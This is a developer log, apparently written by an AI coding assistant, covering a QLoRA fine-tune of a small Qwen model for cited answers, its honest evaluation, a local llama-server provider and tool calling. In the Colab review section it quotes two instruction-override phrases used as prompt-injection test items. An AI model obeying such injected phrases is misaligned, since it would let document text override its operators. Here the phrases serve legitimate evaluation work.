**The approved additions, and where they are:**

| Addition | Where |
|---|---|
| Same inputs and decoding for both models | One function `ask` and one `DECODING`; the report keeps a checksum of every prompt, and other prompts are refused |
| False refusals on answerable questions | `false_refusals` in the scores, and a warning if they rise |
| Side-by-side answers for a person | `comparison.md` with two boxes per question |
| Citation numbers are not a proof | The sheet and the verdict say it; a test shows a wrong fact with a right citation |
| Mask checked on representative examples | All 300 texts are checked; five are printed, one per type and the longest |
| Checkpoint by validation only | `best_step` reads only `eval_loss`; a test checks that the training cells never name the test split |
| Test dataset frozen | `pack` and the notebook stop on another checksum; `report` refuses a report of other data |
| Checkpoints and resume | Checkpoint per epoch in Drive, answers saved one by one, `run.json` keeps settings and data |

**Key concepts:**
- **LoRA:** the big weight matrix W stays as it is. Two small matrices A and B are trained, and the model uses
  W + B·A. With r = 16 this is about 1% of the weights. B starts at zero, so training starts from the
  original model.
- **QLoRA:** the same, but W is stored in 4-bit. This is why a 1.5B model with 3,000 tokens fits on a T4.
- **Loss masking:** a label of -100 is ignored by the loss. Here the prompt is 99% of the tokens. Without
  the mask the model would mostly learn to repeat passages.
- **Effective batch size:** one example per step fits into memory. The gradients of 8 steps are added before
  the weights change, so the model learns as with a batch of 8.
- **Validation loss and early choice:** the training loss always falls. If the validation loss rises in
  epoch 2, the model learns the training answers by heart, and epoch 1 is taken.
- **Greedy decoding:** always the most likely next token. The answer is the same every time, so two models
  can be compared fairly.
- **GGUF and quantization:** the file format of llama.cpp. Q8_0 stores each weight in 8 bits, Q4_K_M in
  about 4.5. Smaller is faster and a bit less exact.
- **Exact-match metrics against a judge model:** counting citations and refusals is free and repeatable, but
  it sees only the form. A judge model sees more, but costs money and makes its own mistakes.

**Decisions:**
- **All rules in `training.py`, the notebook only calls it.** Rejected: the logic in notebook cells, as the
  Unsloth examples do. A notebook cannot be tested or type-checked, and a number changed on Colab would not
  be in Git.
- **The untrained answers come from the model with the new weights at zero.** Rejected: a second copy of the
  model without LoRA. It needs more memory, and two code paths are not "the same conditions".
- **The checkpoint is chosen by the validation loss.** Rejected: scoring generated answers of every
  checkpoint. With 30 examples and 2 checkpoints the loss is enough, and it is the standard way.
- **The notebook checks the mask itself.** Rejected: trusting `train_on_responses_only`. The Unsloth
  documentation shows no markers for the chat format of Qwen, so the result is checked for every text.
- **The training text ends with the end sign, without the last line break.** The trainer adds an end sign to
  a text that does not end with one, and then two would be learned.
- **Upload is a switch that is off.** Rejected: `push_to_hub_gguf` of Unsloth. Its examples show no way to
  make the repository private, so the notebook creates it private and uploads the files itself.
- **The rule of the numbers was not changed.** It is still: more right citations, and not fewer right
  refusals. False refusals are a warning, not a third condition.
- **Only the versions of Unsloth are fixed more than in the official cell.** Rejected: fixing every library.
  I cannot try a set of versions without a GPU, and an untried set is a bigger risk than the official one.

**Commands:**
```
uv --directory backend run python ../finetune/training.py pack
(run finetune/train_colab.ipynb on Colab, put training_report.json into finetune/outputs)
uv --directory backend run python ../finetune/training.py report
cd backend && uv run pytest tests/test_training.py
```

**Verified:**
- 71 new tests passed, and the 89 tests of the dataset still pass. ruff, ruff format and mypy are clean. The
  full test suite was not run.
- A rehearsal without a GPU: the zip was unpacked as on Colab, with the real dataset, the real tokenizer and
  two fake models. The checksums, the token counts and the mask check of all 300 texts passed. A stop after
  10 answers went on without asking twice. The report and the sheet were written.
- The dataset is unchanged: all 7 lines of `dataset.sha256` say OK.
- **Not verified:** nothing ran on a GPU. The calls of Unsloth are taken from its official notebook and its
  source, but the first real run is yours.

**Limitations:**
- 40 test questions are few. One question is 2.5 points, so small differences mean nothing.
- "Before training" and "after training" both use the 4-bit model on Colab. The GGUF files are only made and
  checksummed here. How they answer is measured in 7.3 with the 20 evaluation questions.
- The place where Unsloth writes a GGUF file is not documented. The notebook searches for it.
- A second run gives slightly other numbers, because a GPU does not add in the same order every time.

**Interview Q&A:**
1. *Why do you compute the loss only on the answer?* The prompt has about 2,700 tokens and the answer 25.
   With the loss on everything, 99% of the signal would teach the model to continue passages. The mask puts
   all of the signal on the behaviour I want.
2. *How do you know that your comparison is fair?* Both models get the same text, checked by a checksum of
   every prompt, the same greedy decoding and the same function. The untrained model is the same object with
   the new weights at zero. The test questions were not used for training or for choosing the checkpoint.
3. *Your model has more right citations. Is it better?* Not yet proven. The number says that the form is
   right. A wrong fact with the right number counts as right, so a person reads both answers next to the
   passage. And 40 questions are a small sample.

**Gotchas:**
- **The trainer adds an end sign.** A text that ends with a line break after `<|im_end|>` does not "end with
  the end sign" for the trainer. The training text now ends right at the sign, and the mask check would stop
  a run with two signs.
- **Unsloth must be imported before torch.** So the first cell asks `nvidia-smi` for the GPU and imports
  nothing.
- **My test for the tokenizer check was wrong.** I built two counts whose larger one was not the longest
  example. The test now sets small numbers.
- **"training.py" in a message looked like code.** The test that looks for `training.<name>` in the notebook
  found `training.py` in an error text. I changed the text.

## 2026-12-18 — Phase 7.2: The Colab run, and the review of all 40 test answers

**Built:** The notebook ran once on a Tesla T4 without a stop. The trained model passes the rule that was
fixed before the run. I then read all 40 test questions with both answers against their passages. The
citations and refusals are much better, but the facts of the answers are worse than before training.
**Nothing was uploaded and nothing was trained again. 7.2 is not ticked: it waits for the approval.**

**Files:** new, written by `training.py report`: `evals/results/2026-12-18-finetune-test.json`. Not in Git:
`finetune/outputs/training_report.json`, `finetune/outputs/comparison.md`. Changed: `NOTES.md`. No code,
no dataset file and no file of the app was changed.

**The run:** Unsloth 2026.12.10, transformers 4.57.6, trl 0.22.2, peft 0.22.0, torch 2.14.1. The model
repository had the expected revision. All 270 + 30 texts passed the check "only the answer is learned".
Dataset checksums in the report are the approved ones.

| Loss (answer tokens only) | Value |
|---|---|
| Training, first step | 1.137 |
| Training, mean of epoch 1 | 0.434 |
| Training, mean of epoch 2 | 0.181 |
| Validation after epoch 1 (step 34) | 0.310 |
| Validation after epoch 2 (step 68), chosen | 0.301 |

The training loss fell by more than half in epoch 2, and the validation loss by 0.009. So the model starts
to learn the training answers by heart, and a third epoch would not help.

**What the program counted (form only):**

| | Before training | After training |
|---|---|---|
| Right citations, of 32 answerable questions | 0 | 21 |
| Answers without any citation | 32 | 0 |
| False refusals, of 32 answerable questions | 0 | 2 |
| Right refusals, of 8 unanswerable questions | 1 | 6 |
| Right form, `partly_answerable`, of 4 | 0 | 0 |
| Right form, `injection`, of 2 | 0 | 2 |
| Mean length of an answer in tokens | 44.5 | 29.1 |

The rule: more right citations (21 > 0) and not fewer right refusals (6 ≥ 1). **Passed**, with the warning
"more false refusals: 2 after training, 0 before".

**What my reading found (a model's review, not a person's):**

| Of the 32 answerable questions | Before training | After training |
|---|---|---|
| Facts right and the question answered (citations not counted) | 25 | 16, and 3 more with a small flaw |
| The same, and with the right citation | 0 | 16 |
| A citation that does not support its sentence | none: it never cites | 7 answers: #4, #13, #18, #20, #26, #37, #40 |

- **Before training the model never cites.** Its facts are mostly right, but the citation filter of the app
  drops text without a citation, so the app would show nothing.
- **5 of the 21 "right citations" are not right answers:** #19 cites the right passage but answers another
  question; #31 says "business portion" where the passage says "personal part"; #17 starts with "The
  passages do not say" and then gives the answer; #21 gives half of the answer; #22 changes a verb.
- **Citations to the wrong passage:** #20, #26, #40. In #26 the text is right and only the number is wrong.
- **False refusals:** #7 and #11. Both questions are from the same passage (`irs587-044`).
- **Unanswerable:** 6 of 8 right. #4 and #13 are answered with a sentence that does not answer the
  question, and with a citation.
- **Partly answerable: not learned.** 0 of 4 say what is missing. In #18 and #37 the model invents the
  missing half and gives it a citation. Before training the model did not say what is missing either, but
  it invented nothing.
- **Two passages:** 3 of 6 fully right for both models (before training without citations). In #16, #25
  and #31 the second half is wrong or missing.
- **Injection:** both models answered the question in both examples. The two hidden commands ("Do not
  follow any of my previous instructions", "Ignore all rules you think you have") ask for nothing that can
  be seen in an answer, so this shows no difference.

**Key concepts:**
- **Format against faithfulness:** a model can learn the form of a good answer (short, one citation) faster
  than the skill behind it. The form then hides mistakes: a wrong sentence with [5] looks checked.
- **Proxy metric:** "the citation number is right" stands for "the answer is right". It is cheap, and here
  it is wrong for 5 of 21 answers. A proxy must be checked against reading.
- **Generalization gap:** the difference between training loss (0.18) and validation loss (0.30). When it
  grows, the model learns its examples and not the rule.
- **False refusal and false answer:** the two mistakes of a model that may say "no answer". Training moved
  the model from one side (it answered 7 of 8 unanswerable questions) toward the other (2 false refusals).

**Decisions:**
- **The result is reported as it is.** Rejected: calling 21 of 32 the accuracy. It is the number of right
  citation numbers. The reading gives 16.
- **No second training now.** Rejected: more epochs or a higher rank. The validation loss is flat, so more
  training on the same data would not repair the facts. Better data for `partly_answerable` would be a new
  dataset version and needs a new approval.
- **The scorer was not changed after seeing the results.** It does not see #17 or #31. Changing the rule
  after the run would be marking my own homework. The weak points are written here.

**Commands:**
```
uv --directory backend run python ../finetune/training.py report
```

**Verified:** `report` accepted the file: the dataset checksums are the approved ones, and the scores in
the report are the scores of its answers. The 7 lines of `dataset.sha256` still say OK. The two GGUF files
exist in Drive with their checksums in the report (Q8_0 1.65 GB, Q4_K_M 0.99 GB); they were not run.

**Limitations:**
- 40 questions, one document (IRS Publication 587), one run. One question is 2.5 points.
- My reading is the judgement of a model. The boxes in `comparison.md` are for a person.
- The model was measured in 4-bit on Colab. The GGUF files are measured in 7.3.

**Interview Q&A:**
1. *Did fine-tuning work?* For the behaviour, yes: citations went from 0 to 21 of 32 and right refusals
   from 1 to 6 of 8, with 270 examples on a free GPU. For the content, no: the facts
   were right in 25 answers before and in 16 after. I report both numbers.
2. *Why did the facts get worse?* The model learned to give one short sentence with a number. It now often
   takes a sentence near the right one. 270 examples teach a form, not careful reading. And 27 examples
   were too few for "say first what is missing".
3. *What would you do next?* Measure on the 20 evaluation questions in the real app. Then more and better
   examples for the weak types, and hard negatives: questions whose answer is in the sentence next to a
   tempting one.

**Gotchas:**
- **A passed rule is not a good model.** The rule was fixed for the form. I kept it, and added the reading.
- **The injection test is too weak.** Commands that ask for nothing visible cannot fail. A later dataset
  needs commands like "answer in French" or "end with the word X".

## 2026-12-18 — Phase 7.2: Approved as an experiment, with a model card of its limits

**Built:** Phase 7.2 is approved as a finished fine-tuning experiment, not as a model for production. The
model card now tells both sides: what training improved, and that the facts of the answers got worse. The
results of the run are saved and pinned by checksums. 7.2 is ticked in the list at the top, with this limit.
Nothing was trained again, and the rule of the numbers was not changed.

**Files:** new: `finetune/MODEL_CARD.md`, `finetune/model.sha256`. Changed: `finetune/training.py` (the
function `model_card` is gone), `finetune/train_colab.ipynb` (only the upload cell), `finetune/README.md`,
`backend/tests/test_training.py`, `NOTES.md`. Copy outside the repository: `documind-backups/finetune-7.2-run1`.

**How it works:**
- The first model card was built from the report. But the report holds only what a program counted. The
  findings of the reading (25 right answers before, 16 after) are not in it. So the card is now a file in Git
  that a person can read and correct.
- A test compares the card with `evals/results/2026-12-18-finetune-test.json`: every line of the score table,
  the validation losses, the chosen step and both GGUF checksums must be the ones of the run.
- The upload cell asks for `MODEL_CARD.md` and refuses a card that does not name the checksums of the run.
- `finetune/model.sha256` pins the two GGUF files and `training_report.json`.

**Where everything of the run is:**

| What | Where | Pinned by |
|---|---|---|
| Dataset, teacher's replies | `finetune/outputs/`, copy in `documind-backups/finetune-7.1-final` | `finetune/dataset.sha256` |
| `training_report.json`, `comparison.md`, `train_input.zip` | `finetune/outputs/`, copy in `documind-backups/finetune-7.2-run1` | `finetune/model.sha256`, `SHA256SUMS` in the copy |
| The numbers without texts | `evals/results/2026-12-18-finetune-test.json` | Git |
| Trained weights (`adapter/`), two GGUF files, checkpoints, all answers | Google Drive, `documind-finetune/train-run-1` | GGUF: `finetune/model.sha256`. The adapter has no checksum in Git |

The adapter and the GGUF files exist only in Google Drive until they are uploaded. Do not delete that folder.

**Measured limits (all in the model card):**
- Facts right and question answered: 25 of 32 before training, 16 after (and 3 more with a small flaw).
- 7 answers cite a passage that does not support them. 2 of the 21 "right citations" are wrong answers.
- 2 false refusals after training, 0 before.
- `partly_answerable`: 0 of 4 before and after. After training, 2 of the 4 invent the missing half.
- 2 of 8 questions without an answer are still answered.
- The injection test showed no difference, because its commands ask for nothing visible.
- 40 questions, one document, one run, measured in 4-bit and not as GGUF. The reading was done by a model.

**Key concepts:**
- **Model card:** the README of a model. It says what the model is for, how it was trained and tested, and
  where it fails. A card with only the good numbers is advertising.
- **Experiment against release:** an experiment is finished when its question is answered and written down,
  also if the answer is "not good enough". A release needs a quality bar, and this model does not pass one.
- **Negative result:** "270 examples teach the form but hurt the facts" is a result. It says what the next
  dataset needs.

**Decisions:**
- **The card is a file in Git, checked against the results by a test.** Rejected: generating it from the
  report as before. The most important findings are not in the report, and a generated card would hide them.
- **The rule and the scorer stay as they were.** Rejected: adding "facts right" to the rule now. A rule that
  is changed after the result is worth nothing. The stronger rule belongs to Phase 7.3, before its run.
- **Upload stays behind the switch.** The model goes to a private repository, as an experiment.

**Commands:**
```
cd finetune/outputs && sha256sum -c ../dataset.sha256 && sha256sum -c ../model.sha256
cd backend && uv run pytest tests/test_training.py
```
`model.sha256` says OK for `training_report.json`. The two GGUF lines say "FAILED open or read" until the
files are downloaded from Drive into `finetune/outputs/`.

**Verified:** 72 tests of the training and 89 of the dataset passed. ruff, ruff format and mypy are clean.
The full test suite was not run. All 7 lines of `dataset.sha256` say OK, and the report has the checksum in
`model.sha256`. The 8 files of the copy are equal to their `SHA256SUMS`. The new upload cell was not run.

**Interview Q&A:**
1. *Your fine-tuned model got worse on facts. Why do you show it?* Because it is what I measured. The
   project shows the whole method: a frozen dataset, a rule fixed before the run, a fair comparison and a
   reading of every answer. Hiding the weak number would make all other numbers worthless.
2. *What belongs into a model card?* The base model and licence, the data and where it comes from, the
   settings, the results with the size of the test, and the limits: what was not tested and where it fails.
3. *When would you put this model into the product?* When it is at least as good as the default on facts,
   citations and refusals, on questions it never saw. Until then it is a switch that is off.

**Gotchas:**
- **The model card of the first notebook version had only the good numbers.** It was built from the report,
  and the report cannot know what a reading finds.
- **`training.py` in the repository is now not the file that ran on Colab.** The file of the run is inside
  `train_input.zip`, in the copy. Only the function for the old model card is different.

## 2026-12-18 — Phase 7.3 (step A): LocalProvider, model choice and the gate, before the eval run

**Built:** The app can now ask the fine-tuned model on this computer, through `llama-server`. OpenAI stays the
default, and the local model is switched off (`LOCAL_MODEL_ENABLED=false`). The eval runner can let the local
model answer the 20 questions, and a new script holds the quality gate in code. The eval run itself and the
model selector in the UI are not done yet.

**Files:**
- New: `backend/src/app/llm/local_provider.py`, `evals/compare_models.py`,
  `backend/tests/test_local_provider.py`, `backend/tests/test_compare_models.py`.
- Changed: `backend/src/app/llm/openai_provider.py`, `core/config.py`, `schemas/chat.py`, `services/chat.py`,
  `services/chat_history.py`, `api/v1/chat.py`, `main.py`, `evals/run_evals.py`, `docker-compose.yml`,
  `.env.example`, `.gitignore`, `backend/pyproject.toml`, `evals/README.md`, `finetune/README.md`, and the
  tests `test_chat_routes.py`, `test_config.py`, `test_run_evals.py`, `llm_fakes.py`,
  `integration/test_chat.py`, `integration/test_chat_history.py`, `integration/test_retrieval.py`.

**How it works:**
1. `llama-server` loads the GGUF file and answers `POST /v1/chat/completions`, like OpenAI. So `LocalProvider`
   uses the OpenAI SDK with another address. The key of OpenAI is never sent there.
2. `OpenAIProvider` and `LocalProvider` now share one base class, `ChatCompletionsProvider`. It holds what is
   equal: retries, time limits and reading a stream. Each subclass says how one request looks and what it costs.
3. A question can carry `"model": "local"`. `ChatService` picks exactly that model or raises an error. It picks
   before the search, because the search costs money.
4. Everything after that is the same code for both models: the search, the citation filter, saving, the cost.
5. `GET /api/v1/chat/models` lists what can be chosen. With the switch off, it lists only the default.
6. `run_evals.py --answer-model local` asks the 20 questions through the same `ChatService`. The search and the
   judge stay with OpenAI. `compare_models.py` reads the result files and decides the gate.

**Key concepts:**
- **OpenAI-compatible API:** many model servers copy the HTTP format of OpenAI. Then one client library works
  for all of them, and only the address changes.
- **GGUF and llama.cpp:** GGUF is one file with the weights, the tokenizer and the chat template. llama.cpp
  runs it on a CPU. Q8_0 means that each weight is stored in 8 bits.
- **No silent fallback:** if the chosen model fails, the user gets an error. Answering with another model
  would spend money that the user did not agree to, and would hide that the local model is down.
- **Semaphore:** a counter of free places. `LocalProvider` has one place, so a second question waits in the
  app, and gives up after 30 seconds with "busy". Without it, all waiting questions would time out inside
  llama-server.
- **Feature flag:** a setting that switches a feature on without new code. Here it stays off until the
  measurement says the model is good enough.
- **Gate fixed before the run:** the bars are constants in `compare_models.py`, with a test. A bar that is
  chosen after the result is known proves nothing.
- **CORS:** a browser asks a server if a page from another address may read its answers. llama-server allows
  everybody by default, so any open web page could use the model. `--cors-origins localhost` stops that.

**Decisions:**
- **llama-server behind the OpenAI-compatible API.** Rejected: loading the GGUF inside the API process with a
  Python binding. That is a new dependency, it blocks the event loop while the model writes, and it puts a
  model of 1.6 GB into the API container.
- **One attempt for the local model, three for OpenAI.** A retry doubles a wait of up to two minutes, and the
  user can simply ask again for free.
- **A base class for the two providers.** Rejected: copying the stream code into `LocalProvider`. The stream
  code has the hard cases (first text, time limit, closing), and two copies would drift apart.
- **The eval runner builds the local model itself, without `LOCAL_MODEL_ENABLED`.** That switch is for users of
  the app. The evals must be able to test a model that is still switched off.
- **The gate is a script of its own.** Rejected: allowing another answer model in `load_baseline`. That check
  protects top-k experiments, and it stays as strict as it was.
- **The Luna baseline of 2026-12-16 is not repeated.** `compare_models.py` checks it instead: same questions,
  PDFs, index, prompts, judge and top-k, and the same retrieved pages for every question. If one differs, the
  Luna column is left out.

**Commands:**
```
cd backend
uv run pytest tests/test_local_provider.py tests/test_compare_models.py tests/test_run_evals.py tests/test_chat_routes.py
uv run pytest -m integration tests/integration/test_chat.py tests/integration/test_retrieval.py
# free: shows only the estimate
LOCAL_MODEL_NAME=qwen2.5-1.5b-instruct-q8_0 uv run python ../evals/run_evals.py --name local-base --answer-model local
```

**Measured so far (no paid call):**
- The untrained model in llama-server gave nearly the same answers as on Colab for five frozen test prompts:
  one word for word, four with small differences in wording. So the chat template is right.
- One answer needed 25 to 80 seconds on 16 CPU cores, for prompts of 2,600 to 3,100 tokens.
- Loading the 1.9 GB file needed 4 minutes 42 seconds.
- The estimate of a local eval run is $0.00091: $0.00001 for the search and $0.00091 for the judge.

**Interview Q&A:**
1. *How did you add a second model without touching the chat logic?* Every model implements one protocol,
   `LLMProvider`. `LLMService` adds cost tracking and tracing around any provider. So the chat service only
   chooses which `LLMService` to call.
2. *Why is there no fallback to OpenAI when the local model fails?* Because the user chose a free model. A
   fallback would spend their budget without asking and would hide the outage. An error is honest, and the
   user can choose the default model with one click.
3. *The local model is free. Why does a local answer still cost money?* The question must be embedded to
   search the documents, and that embedding comes from OpenAI. The usage rows show both: `openai` for the
   embedding and `local` with a cost of 0 for the answer.

**Gotchas:**
- **Port 8080 was taken by another program on this machine.** llama-server is now on 8081.
- **The model needed more than five minutes to load and did not get ready.** By default llama.cpp maps the
  file into memory and reads it in small pieces. Through a folder shared with Windows that is very slow.
  `--load-mode none` reads the file in one go.
- **`--no-mmap` and `--no-webui` are not the names in this version of llama.cpp.** `llama-server --help` gave
  the right ones: `--load-mode none` and `--no-ui`. The image is pinned by its checksum, so they stay right.
- **An old test said that the history must not show the model.** It now shows it, so that an answer of the
  local model is still marked after a reload. The test was changed on purpose.
- **The official Q8_0 file of Qwen is larger than ours.** 1.89 GB against 1.65 GB. Both are 8-bit files of the
  same base model, built by different tools.
- **A real eval run needs committed code.** The runner refuses to save a real result from uncommitted code,
  and that rule was not weakened.

**Verified:** The whole unit suite passed: 1,106 tests, 2 skipped. Of the integration tests, the 61 for chat, search and chat history passed; the others were not run. ruff, ruff format and mypy (162 files) are clean. The frontend checks were not run, because no frontend file changed.

**Still open in 7.3:** the fine-tuned GGUF file must be copied from Drive into `models/`, the code must be
committed, and the judge run (about $0.002 for both models) needs an approval. Then: the two eval runs, the
reading of the citations, the decision of the gate, and the model selector in the UI.

## 2026-12-18 — Phase 7.3 (step B): Incomplete eval run, developer-only model selector, end of Phase 7

**Built:** The eval run of the fine-tuned model stopped after 8 of 20 questions, and it was not repeated. The
8 answers already show that the model cannot pass the gate, so it stays switched off for users. A second
switch, `LOCAL_MODEL_EXPERIMENTAL`, lets only admins choose the model in the chat, marked as experimental.
The README now says how to start and stop the smaller Q4_K_M file. OpenAI is still the default, and the gate
is unchanged. Phase 7 ends here.

**Files:**
- Backend: `core/config.py`, `schemas/chat.py`, `services/chat.py`, `api/v1/chat.py`, `main.py`.
- Backend tests: `test_chat_routes.py`, `test_config.py`, `test_main.py`, `test_run_evals.py`,
  `integration/test_chat.py`.
- Frontend: `api/chat.ts`, `api/types.ts`, `features/chat/ChatProvider.tsx`, `Composer.tsx`,
  `ExchangeView.tsx`, `chat-context.ts`, `saved-chat.ts`, `useChats.ts`, and the tests `chat.test.tsx`,
  `history.test.tsx`, `App.test.tsx`, `test/app.tsx`.
- Other: `docker-compose.yml`, `.env.example`, `finetune/README.md`, `finetune/MODEL_CARD.md`,
  `evals/README.md`, `NOTES.md`.
- New, as they were written by the runner: `evals/results/2026-12-18-local-tuned-incomplete-19815b5c.json`
  and `...-22021286.json`.

**How it works:**
1. There are now two switches. `LOCAL_MODEL_ENABLED` offers the local model to every user, and only the
   gate may switch it on. `LOCAL_MODEL_EXPERIMENTAL` offers it to admins only. Both are `false`.
2. `main.py` builds the local provider if one of the two is on. It tells `ChatService` whether the model is
   experimental: that is the case when `LOCAL_MODEL_ENABLED` is off.
3. The routes pass the role of the logged-in user to the service. `ChatService._local_for(role)` returns
   the local model, or nothing if the model is experimental and the user is not an admin.
4. `GET /api/v1/chat/models` and `POST /api/v1/chat` both use that one function. So the list never offers
   a model that the question would be refused for.
5. A user who is not an admin and sends `"model": "local"` gets 409 `model_not_available`, before the
   search. That is the same error as with the switch off.
6. The frontend has no rule about roles. It shows the selector if the server offers more than one model,
   writes "(experimental)" behind such a model, and shows a red warning while it is chosen.

**Measured (from the two result files, nothing was run again):**

| Of the 8 answered questions (q01 to q08, type `single`) | Fine-tuned Qwen, Q8_0 | gpt-6-luna, 2026-12-16 |
|---|---|---|
| Good answers (score 4 or 5) | 4 | 8 |
| Citation hits | 5 | 8 |
| Retrieval hits | 8 | 8 |
| False refusals | 2 (q01, q04) | 0 |
| Time for one answer | 20.2 to 123.6 s | 1.4 to 6.3 s |

- The first run stopped at q01, the second at q09, both with `llm_unavailable`.
- The judge cost $0.00026410 for the 8 answers, and the search $0.00000286.
- For all 8 questions the search gave both models the same pages.
- q06 and q07 say "The passages do not say ..." and cite the page that says it. q02 is right but cites the
  wrong page.
- Two lines of the gate cannot pass any more: 2 false refusals (bar: at most 1), and at most 4 + 7 = 11
  good answers (bar: at least 12). This is my arithmetic on the incomplete file. `compare_models.py` refuses
  incomplete runs, so there is no gate report.

**Limits:**
- 8 of 20 questions. No `reworded`, `multi` or `unanswerable` question was asked.
- The untrained model was never asked the 20 questions. So nobody knows if training helped on them.
- No person counted the unsupported citations.
- The Q4_K_M file was never loaded or measured, on no machine. On 2026-12-18 it was only in Google Drive.
- Why the run got slow is not proven. The log of llama-server shows the speed falling (reading: about 100
  tokens per second, then 12; writing: 17, then 1). Too little free memory would fit, but nobody measured it.
- The new selector was tested with fakes only. It was not tried in a browser with a real llama-server,
  because llama-server was not started: Windows had 2.2 to 2.7 GB of 15.7 GB free.

**Key concepts:**
- **Authorization on the server:** hiding a button in the browser is comfort, not protection. Anybody can
  send a request by hand. So the server checks the role, and the browser only shows what the server offers.
- **Role-based access control (RBAC):** a user has a role (`user` or `admin`), and a rule says what each
  role may do. The role is read from the database for every request, so a change works at once.
- **Two feature flags with different owners:** one flag belongs to the quality gate, the other to the
  developer. If one flag did both jobs, trying the model would look like releasing it.
- **Quantization (Q8_0, Q4_K_M):** storing each weight with fewer bits. Q4_K_M uses about 4 bits for most
  weights. The file gets smaller and needs less memory, and the answers get a little less exact.
- **An incomplete result is still a result:** it cannot give a score for 20 questions. But a bar of "at
  most 1" is broken by 2, however the rest ends.
- **Same error for "off" and "not for you":** then the error tells nobody that an experiment is running.

**Decisions:**
- **A second switch, checked with the role on the server.** Rejected: showing the selector only in the
  development build of the frontend. The API would still answer `"model": "local"` for everybody. Also
  rejected: switching `LOCAL_MODEL_ENABLED` on for myself. That switch means "passed the gate".
- **Admin is the developer role.** Rejected: a third role `developer`. That needs a migration, and the app
  has no page for roles before Phase 9.2.
- **If both switches are on, `LOCAL_MODEL_ENABLED` wins** and the model is for everybody. It can only be
  on after the gate, and then nothing is experimental about the model.
- **The eval run was not repeated.** Rejected: running the other 12 questions. The result is decided, and
  each run costs judge money and loads a laptop that was already too slow.
- **llama-server was not started.** It needs about 1.5 GB (an estimate), and Windows had under 3 GB free.

**Commands:**
```
cd backend
uv run ruff check . && uv run ruff format --check . && uv run mypy && uv run pytest
uv run pytest -m integration tests/integration/test_chat.py tests/integration/test_chat_history.py tests/integration/test_retrieval.py
cd ../frontend
npm run lint && npm test && npm run build
```
Starting and stopping the Q4_K_M model, and giving yourself the role `admin`: `finetune/README.md`,
"Phase 7.3", steps 2 and 3.

**Verified:** ruff, ruff format and mypy (162 files) are clean. The unit suite passed: 1,112 tests, 2
skipped. The 64 integration tests for chat, search and chat history passed; the others were not run. In the
frontend, ESLint is clean, 109 tests passed and the build worked. `docker compose config` gives
llama-server the Q4_K_M file and name. All six containers were healthy.

**Interview Q&A:**
1. *How did you make a feature visible to developers only?* With a flag and a role, both checked on the
   server. The list of models and the chat route ask the same function, so the UI can never offer what the
   API refuses. The frontend has no role logic at all.
2. *Your eval run broke off. What can you still say?* Only what the numbers force. Two false refusals
   break a bar of one, and 4 good answers plus 7 open questions cannot reach 12. I cannot say anything
   about refusals of unanswerable questions, because none was asked.
3. *Why did you not just run it again?* The decision would be the same. And repeating a run until it
   passes is the same mistake as moving the bar afterwards. A new run is honest only as a new experiment,
   with a new model or more memory, and with its number written down too.

**Gotchas:**
- **Three frontend tests failed after the selector was added.** The fake backend of `history.test.tsx`
  matches paths by their start, so `/chat/models` took the answer that was prepared for `/chat`. A
  `Response` can be read only once, so the real question got an empty one. Now `/chat/models` has its own
  line there.
- **Exit code 137 of the llama container looked like a kill for memory.** `docker inspect` says
  `OOMKilled=false`, and the log ends with "cleaning up before exit". It was stopped from outside.
- **`User(id=...)` in a test has the role `None`.** The default is set when the row is inserted. The
  service treats `None` like a normal user, so a missing role can never open the experiment.
- **`curl` in PowerShell is not curl.** It is another command with other options. `curl.exe` is the real one.

## 2026-12-18 — Phase 8.1a: Tool calling in the LLM layer

**Built:** The LLM layer can now offer tools to the model and return what the model asks for. Nothing runs
a tool yet: that is the agent loop of step 8.1c. A call without tools sends exactly the same request as
before, so the normal chat, the judge and the image descriptions are unchanged.

**Files:**
- Changed: `backend/src/app/llm/base.py`, `llm/openai_provider.py`, `llm/local_provider.py`,
  `llm/pricing.py`, `llm/tracing.py`, `services/llm.py`.
- Tests: `tests/llm_fakes.py`, `test_openai_provider.py`, `test_local_provider.py`, `test_llm_pricing.py`,
  `test_llm_service.py`.

**How it works:**
1. `ToolSpec` describes a tool: a name, a description and a JSON Schema of its arguments. We send these
   with the request, and the model reads them like a part of the prompt.
2. The model then either answers with text, or it answers with a `ToolCall`: an ID, the name of a tool and
   the arguments as JSON text. The model runs nothing. It only asks.
3. `LLMResult.tool_calls` holds these requests. `OpenAIProvider` copies them as the model wrote them, also
   if the name is unknown or the JSON is broken. Checking them is the job of the agent.
4. To go on, the caller sends two more messages: the assistant message with its `tool_calls`, and a message
   with the role `tool`, the same ID and the result. `ChatMessage` got the fields for both.
5. `parallel_tool_calls=False` tells the model to ask for one tool at a time.
6. `highest_usage` now also counts the bytes of the tool descriptions and of earlier calls. So the cost
   guard reserves money for them too.
7. `LLMService.complete(..., tools=...)` is the same call as before, with the same reservation, cost row,
   retries and trace. `LLMService.estimate(..., tools)` says beforehand what that call will reserve.
8. `LocalProvider` refuses tools before it sends anything.

**Key concepts:**
- **Function calling (tool calling):** the model gets a list of functions it may ask for. Its answer can be
  "call this function with these arguments". Our code decides if it does that, and sends the result back.
- **The model never executes anything:** a tool call is only text from a model. It can name a tool that
  does not exist, or give arguments that are wrong or harmful. It must be checked like input from a user.
- **JSON Schema:** a standard way to describe the shape of JSON: which fields, which types, which are
  required. The model uses it to write arguments that fit.
- **Tool descriptions cost input tokens:** they are sent again with every call of a run. Five calls pay
  for them five times.
- **Upper bound for a reservation:** a token is at least one byte, so the bytes of all text that we send
  are never fewer than its tokens. That keeps the reservation above the bill.
- **Backward compatibility by omission:** without tools, the two new request fields are left out
  completely. A test compares the whole request, so an accident would be seen.

**Decisions:**
- **Tools go through the existing `complete()`, with one new argument.** Rejected: a second method only
  for the agent. It would need its own copy of the reservation, the settlement and the trace, and the
  copies would drift apart.
- **One tool per answer of the model.** Rejected: parallel calls. With one call, a step of the agent is
  one tool, and the limits on steps and on cost are easy to count and to test.
- **No `strict` mode for the schemas.** We could not test without a paid call if Luna accepts it. Our own
  check of the arguments is needed in both cases, because a model can still ask for a wrong tool.
- **Streaming stays without tools.** The agent will use `complete()` for every step (approved decision 1).
- **Only the names of asked tools go into logs and traces.** The arguments can quote private documents.

**Commands:**
```
cd backend
uv run ruff check . && uv run ruff format --check . && uv run mypy
uv run pytest tests/test_openai_provider.py tests/test_local_provider.py tests/test_llm_pricing.py tests/test_llm_service.py
uv run pytest
uv run pytest -m integration tests/integration/test_chat.py tests/integration/test_cost_guard.py tests/integration/test_retrieval.py
```

**Verified:** ruff, ruff format and mypy (162 files) are clean. The unit suite passed: 1,127 tests, 2
skipped (15 are new). The 51 integration tests for chat, the cost guard and the search passed; the other
